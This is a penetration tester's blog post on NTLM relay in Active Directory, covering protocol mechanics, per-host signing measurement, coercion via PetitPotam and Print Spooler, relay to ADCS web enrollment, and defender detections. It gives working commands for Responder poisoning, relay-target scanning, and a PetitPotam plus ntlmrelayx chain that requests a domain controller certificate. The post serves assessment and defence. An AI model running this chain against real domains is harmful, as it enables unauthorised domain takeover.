# SMB Relay: acting as a user without ever holding a password

NTLM relay is the highest signal-to-noise primitive in post-initial-access work. One poisoning listener, one relay target with signing disabled, and you act as a user without ever touching a credential -- no cracking rig, no password guesses, no lockouts, and a fraction of the log noise that gets an engagement cut short. My thesis after a decade of internal engagements across AD estates at telecom scale: relay succeeds not because networks are badly configured in general, but because signing posture, coercion surface, and identity trust are all per-host facts that nobody can actually answer at domain scale -- and the gap between what the client believes and what the hosts enforce is where the entire attack lives.

## The authentication, down to the bytes

NTLM authentication is a three-message challenge-response over the target protocol (SMB session setup, or HTTP Negotiate): NEGOTIATE_MESSAGE (type 1), CHALLENGE_MESSAGE (type 2), AUTHENTICATE_MESSAGE (type 3). The type-2 message carries an 8-byte server challenge; the type-3 message answers with NTLMv2 response blobs computed from the user's NT hash, the challenge, and a client blob containing a timestamp.

The property relay exploits is structural: the response is computed over the challenge the SERVER chose, so any party who proxies the exchange verbatim can carry the authentication to a different server -- the client authenticates to one endpoint, the attacker replays the same three messages at another. The kill condition is also structural: NTLMv2 has no channel binding of its own; SMB signing, LDAP signing plus channel binding tokens, and Extended Protection for Authentication (EPA) are the mechanisms that bind the authentication to the connection it was meant for. Everything in this field reduces to one question asked per endpoint: which of those bindings are actually enforced here? The interception listener is one flag:

```bash
responder -I eth0 --disable-ess   # LLMNR/NBT-NS/mDNS poisoner, answers only, no WPAD surprises
```

The deeper point: NTLM is a credential that is valid wherever it is presented, and the network's per-host binding configuration is the only thing that decides where that is.

## Signing posture is measured, not declared

The textbook kill condition for SMB relay is SMB signing required everywhere, and every client tells me they have that GPO. What I find when I measure: signing is a per-host negotiated property, and estates that "require" it almost always carry exemptions. Legacy scanner appliances, print servers, OS builds that predate the policy, and GPO mislinks have produced relayable workstation ranges on most internal engagements I have carried out -- on one large telco LAN, three exempted OUs for legacy devices propagated to hundreds of ordinary workstations through a mislinked GPO.

The methodology point is simple: enumerate signing requirements per host from measurement -- a scripted negotiation check across the subnet ranges, or the client's own host-configuration export -- and build the relay target list from the answer, not from the GPO's intent:

```bash
nxc smb 10.10.20.0/24 --gen-relay-list relay-targets.txt
# emits hosts where SMB signing is NOT required -- the honest relay target list
```

"is signing enforced?" is a question the client cannot honestly answer, which means their own risk model for NTLM relay is built on an unmeasured assumption -- and that unmeasured assumption is the finding regardless of whether my relay lands.

## Where the relay has to land to matter

Relaying a domain user onto a workstation they could already reach with a password spray is not a finding; it is a demo. The relay only counts when the relayed identity reaches something the identity could not reach directly: local administrator on another tier, ADCS enrollment rights on a template that issues domain-authentication certificates, a delegation primitive, a privileged group. Target selection is therefore the whole craft -- I map relayable hosts against the auth context of the identities likely to authenticate toward me (service accounts backing web farms are the prize), and rank targets by what the relayed credential unlocks. The economics also favor relay over cracking: NTLMv2 hashes from Responder captures take GPU time and may never crack; the same authentication relayed takes seconds and produces live authorization. That asymmetry is why I treat relay capability as the primary internal-access primitive and hash cracking as the fallback, not the plan.

## Coercion is what makes relay a chain, not a lottery

Passive LLMNR/NBT-NS poisoning waits for a user to mistype a host, and mature SOCs monitor exactly those broadcasts, so the passive opener lights up a dashboard in minutes. The deliberate version is coercion: make a chosen host authenticate to me. PetitPotam (CVE-2021-36942) coerced machine authentication via MS-EFSRPC's `EfsRpcOpenFileRaw` and became the canonical path to pointing a domain controller at an ADCS relay; Print Spooler coercion via MS-RPRN's `RemoteFindFirstPrinterChangeNotification`, and DFSCoerce-style abuse of DFS operations, extend the same idea. Coercion plus relay to ADCS web enrollment yields a certificate for the coerced machine account -- domain authentication material -- and the chain converts unauthenticated network position into a domain foothold:

```bash
# coercion: DC authenticates to attacker host (lab-verified target, agreed window)
python3 petitpotam.py -d corp.local attacker-host@80/cert.corp.local 10.0.0.11
# relay to ADCS with NTLM relay support compiled in; ask for a machine certificate
python3 ntlmrelayx.py -t https://10.0.0.5/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
```

On the defense side, the structural dampers are known: EPA on the IIS enrollment endpoints, Kerberos-only authentication, and NTLM blocking. The assessment question is whether the hardening was actually applied and whether the coercion endpoints remain reachable from user segments. Any RPC endpoint that will make a machine authenticate on request is a relay primitive, and exploitability is never about the coercion alone -- it is about what on the network accepts the coerced authentication without signing or channel binding.

## The dampers and where they leak

The controls that actually kill relay are enumerable: SMB signing required (not merely enabled) on all hosts, LDAP signing and channel binding enforced on the directory (the CVE-2017-8563 hardening era, still incompletely deployed), EPA on ADCS enrollment interfaces, Kerberos preference, and ideally NTLM blocked outright via policy. The field reality is a gradient.

IPv6 adds a twist I use regularly: Windows hosts answer rogue DHCPv6 and IPv6 DNS answers (mitm6's technique) even where IPv4 defenses are tuned, and because the attacker's resolver then sees the DNS authentication traffic, the relay surface widens in estates that treated IPv6 as not-yet-production. Even where signing blocks SMB relay, HTTP and LDAPS endpoints without the same protections remain relay targets -- which is why relay assessment is an endpoint-inventory exercise as much as a poisoning exercise. The priority table I assess against:

| Endpoint | Binding controls | Typical field state | Relay viability |
|---|---|---|---|
| SMB (445) | signing required? | mostly required, exemption tails | dead where required, alive on exemptions |
| LDAP (389) | signing + CBT | signing off or unset on legacy DCs | viable pre-hardening |
| LDAPS (636) | channel binding (CVE-2017-8563 fixes) | often left "never" on the forest CBT setting | viable if CBT never |
| ADCS web enrollment | EPA / Kerberos | EPA absent on a large fraction | the critical chain |
| HTTP services (proxy auth, SCOM) | Negotiate with EPA | rarely enforced | viable, underrated |

## Opsec for the operator and the SOC that watches

Relay tooling is loud on the wire in ways that matter for engagement longevity. Poisoning answers on LLMNR/NBT-NS are visible to any monitoring deployed for exactly that event; my practice is to scope poisoning to agreed subnets and windows, prefer coercion of designated test targets over broad coercion, and keep the chain short -- capture, relay, prove authorization, stop.

The defender telemetry that catches this class, in the identifiers I actually build detections on: Windows Security event 5807 (clients blocked because they are not on the DC's IP calculated list, a sign of network drift the coercion chains exploit), 4624 logons type 3 with NTLM where the source host is not a known proxy of that identity, 4776 NTLM validation failures in bursts from one source (relay retries), and the coercion signatures themselves -- EFSRPC or spooler spikes from a single host (Microsoft-Windows-SMB-Server and RPC Firewall telemetry where available). The single highest-yield control is the boring one: LDAP signing and channel binding enforced fleet-wide and verified by measurement, because it kills the ADCS-to-domain chain, which is the chain that matters. And the honest detection gap: LLMNR/NBT-NS poisoning alerts tell you somebody ran Responder, not that a relay landed -- the landed relay looks like legitimate NTLM logons from the wrong place, which only per-identity source baselines can flag.

One pattern that repeats: every client I have asked could produce their "signing required" GPO within minutes, and none could tell me which hosts it did not apply to. On the estate where the mislinked OU propagated to six hundred workstations, the GPO link was broken during a 2019 restructuring and every audit since had read the GPO, not the hosts. Measurement found it in forty minutes. Documents answer questions about documents; only hosts answer questions about hosts.

NTLM relay is not a network misconfiguration -- it is the default behavior of a protocol the estate never finished measuring.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
